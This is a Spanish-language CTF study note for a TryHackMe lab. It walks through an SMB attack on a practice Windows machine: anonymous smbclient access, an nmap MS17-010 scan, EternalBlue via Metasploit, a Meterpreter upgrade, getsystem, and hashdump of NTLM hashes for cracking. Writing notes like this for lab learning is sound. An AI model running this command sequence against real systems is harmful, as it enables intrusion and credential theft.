---
aliases:
  - "#smb"
---
# SMB - Notas de Ataque

SMB es un protocolo TCP/IP que permite compartir archivos en la red: impresoras, discos de otros equipos, etc. Los equipos tienen su propio disco duro pero también quieren acceder a recursos de otros equipos en la red.

Lo primero es verificar si el objetivo tiene SMB activo. Puede estar en Windows **o** en Linux.

Se puede usar **Enum4Linux** para obtener mucha información del SMB: usuarios, nombre del servidor, shares disponibles, etc.

## Conectarse con smbclient

```bash
smbclient //10.64.168.223/profiles -U Anonymous -p 445
# Password: (dejar vacío, Enter)
# Si entra, podemos navegar y traer documentos
```

Podemos conectarnos como `Anonymous` sin contraseña y traer documentos del servidor.

---

## Herramientas usadas

|Herramienta|Uso|
|---|---|
|`nmap`|Escaneo de puertos y detección de vulnerabilidades|
|`Metasploit`|Explotación con EternalBlue|
|`enum4linux`|Enumeración de shares y usuarios SMB|
|`smbclient`|Acceso manual a recursos compartidos|
|`hashdump`|Extracción de hashes NTLM|

---

## Conceptos clave

### LHOST vs RHOST

- **LHOST** → tu IP (atacante) — la de `tun0` cuando usas VPN de THM
- **RHOST** → IP de la máquina víctima (CTF)

```bash
# Ver tu IP de VPN
ip a show tun0
```

### Tipos de sesión en Metasploit

- **Shell básica** → limitada, sin cifrado
- **Meterpreter** → completa, cifrada, con post-explotación

---

## Flujo de ataque completo

### 1. Escaneo con nmap

```bash
nmap -sV -sC --script vuln -p 445 <IP_VICTIMA>
# Buscar: smb-vuln-ms17-010
```

### 2. Explotar con EternalBlue

```bash
use exploit/ms17_010_eternalblue
set RHOSTS <IP_VICTIMA>
set LHOST <TU_IP_TUN0>
run
```

### 3. Pasar shell a Meterpreter

```bash
# Desde la shell activa:
background   # o Ctrl+Z

use post/multi/manage/shell_to_meterpreter
set SESSION <numero_sesion>
set LHOST <TU_IP_TUN0>
run

# Conectar a la nueva sesión Meterpreter
sessions -l
sessions -i <nueva_sesion>
```

### 4. Escalar privilegios

```bash
getsystem
getuid   # debe mostrar: NT AUTHORITY\SYSTEM
```

### 5. Extraer hashes

```bash
hashdump
```

Formato del hash:

```
usuario:RID:hash_LM:hash_NT:::
```

- **Hash LM** → `aad3b435b51404eeaad3b435b51404ee` (vacío, ignorar)
- **Hash NT** → el que importa, crackear en https://crackstation.net

---

## Flags de la sala

|Flag|Ubicación|
|---|---|
|Flag 1|Dentro del output del exploit / enumeración inicial|
|Flag 2|`C:\Windows\System32\config\` (donde Windows guarda contraseñas - SAM)|
|Flag 3|`C:\Users\Jon\Desktop\flag3.txt`|

---

## Comandos útiles en Meterpreter

```bash
sessions -l              # listar sesiones activas
sessions -i <n>          # conectar a sesión
background               # dejar sesión en segundo plano
getsystem                # escalar a SYSTEM
getuid                   # ver usuario actual
hashdump                 # extraer hashes NTLM
search -f flag*.txt      # buscar archivos de flags
cd C:\\Users             # navegar directorios
ls                       # listar archivos
cat <ruta>               # leer archivo
migrate -N explorer.exe  # migrar proceso (estabilizar sesión)
```

---

## Troubleshooting

|Problema|Causa|Solución|
|---|---|---|
|Sesión abre y se cierra|Proceso inestable|`migrate -N explorer.exe` rápido|
|`sessions -l` vacío|Sesión murió|Volver a correr el exploit|
|No abre sesión|LHOST mal puesto|Verificar con `ip a show tun0`|
|Timeout|Máquina caída|Resetear la máquina en THM|
|`shell_to_meterpreter` falla|SESSION incorrecto|Verificar número con `sessions -l`|

---

## Notas

- El número de SESSION en `shell_to_meterpreter` debe coincidir con el número de tu shell activa
- Si ya eres SYSTEM (`Already running as SYSTEM`), no necesitas hacer más escalada
- Los hashes NTLM se pueden crackear en [CrackStation](https://crackstation.net/)
- El usuario relevante en esta máquina es **Jon**